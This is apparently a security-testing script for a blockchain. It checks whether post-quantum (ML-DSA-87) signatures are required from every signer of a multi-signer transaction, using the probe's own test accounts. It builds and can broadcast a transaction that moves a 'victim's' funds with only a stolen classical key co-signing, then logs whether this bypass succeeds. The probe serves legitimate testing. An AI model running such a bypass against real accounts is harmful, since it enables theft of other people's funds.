#!/usr/bin/env node
// #217 probe: does the chain enforce PQC on EVERY signer of a multi-signer tx, or only on one?
// Q-Day model: Mallory has her own hybrid account (signer 0, PQC extension) and Ana's STOLEN
// classical key (signer 1, secp256k1 only). Ana's account has a registered ML-DSA-87 key, so a
// classical-only tx from her alone is refused (bergwacht qday). Here Ana's 0.01 QOR → Mallory.
//   node scripts/cosigner-probe.mjs [--send]
import { writeFileSync } from "node:fs";
import { StargateClient } from "@cosmjs/stargate";
import { resolveSignBytesVersion, fetchPqcStatus } from "@qorechain/sdk";
import { createRdkRegistry, signerFromEnv, pqcKeypairFromEnv } from "@qorechain/rdk";
import { CHAIN, EXPLORER, rdk, loadAccount } from "../src/lib.mjs";
import { buildMultiSignerHybridTx } from "../src/atomic-drill.mjs";

const REST = rdk.network.endpoints.rest;
async function account(role, pqc) {
  const env = { QORE_MNEMONIC: loadAccount(role).mnemonic };
  const signer = await signerFromEnv(env);
  const [a] = await signer.getAccounts();
  const j = await (await fetch(`${REST}/cosmos/auth/v1beta1/accounts/${a.address}`)).json();
  const base = j.account?.base_account ?? j.account;
  return { role, address: a.address, signer, pqcKeypair: pqc ? (await pqcKeypairFromEnv(rdk, a.address, env)).keypair : undefined,
    accountNumber: BigInt(base.account_number), sequence: BigInt(base.sequence ?? 0) };
}
const bal = async (a) => BigInt((await (await fetch(`${REST}/cosmos/bank/v1beta1/balances/${a}/by_denom?denom=uqor`)).json()).balance.amount);
const mallory = await account("operator", true);
const ana = await account("ana", false); // classical key only: the "stolen" one
const st = await fetchPqcStatus({ rest: REST, address: ana.address });
console.log(`victim ${ana.address}: ML-DSA-87 key registered on chain: ${st.registered}`);
const send = (from, to, amount) => ({ typeUrl: "/cosmos.bank.v1beta1.MsgSend", value: { fromAddress: from, toAddress: to, amount: [{ denom: "uqor", amount: String(amount) }] } });
const messages = [send(mallory.address, mallory.address, 1), send(ana.address, mallory.address, 10_000)];
const signBytesVersion = await resolveSignBytesVersion({ chainId: CHAIN, rest: REST });
const { txRawBytes } = await buildMultiSignerHybridTx({
  registry: createRdkRegistry(), messages, chainId: CHAIN, signers: [mallory, ana], pqcFor: [0], signBytesVersion,
  memo: "bergwacht #217 probe: co-signer with a classical-only signature", fee: { amount: [{ denom: "uqor", amount: "60000" }], gas: "400000" },
});
const before = await bal(ana.address);
if (!process.argv.includes("--send")) { console.log("dry run (add --send)"); process.exit(0); }
const c = await StargateClient.connect(rdk.network.endpoints.rpc);
let outcome;
try {
  const r = await c.broadcastTx(txRawBytes, 60_000, 1_000);
  outcome = { accepted: r.code === 0, code: r.code, log: r.rawLog?.slice(0, 300) ?? "", tx: r.transactionHash };
} catch (e) { outcome = { accepted: false, log: e.message.slice(0, 400) }; }
c.disconnect();
const after = await bal(ana.address);
console.log(`${outcome.accepted ? "ACCEPTED (PQC bypass!)" : "refused"}: ${outcome.log}`);
console.log(`victim balance ${before} → ${after} uqor`);
writeFileSync(new URL("../evidence/cosigner-probe.json", import.meta.url), JSON.stringify({
  kind: "bergwacht-cosigner-probe", issue: 217, chainId: CHAIN, at: new Date().toISOString(),
  question: "Does the chain enforce the hybrid (ML-DSA-87) signature on EVERY signer of a multi-signer tx?",
  setup: { signer0: `${mallory.address} (hybrid, PQC extension)`, signer1: `${ana.address} (registered ML-DSA-87 key; signs secp256k1 only = the stolen classical key)`, messages: ["MsgSend signer0 → signer0 1 uqor", "MsgSend ana → signer0 10000 uqor"] },
  outcome, victimBalance: { before: String(before), after: String(after) },
  alsoFound: "two PQC extensions in one tx are refused: 'a transaction carries at most one' (simulate), so two hybrid accounts cannot co-sign one tx; the #217 drill uses authz instead",
}, null, 2) + "\n");
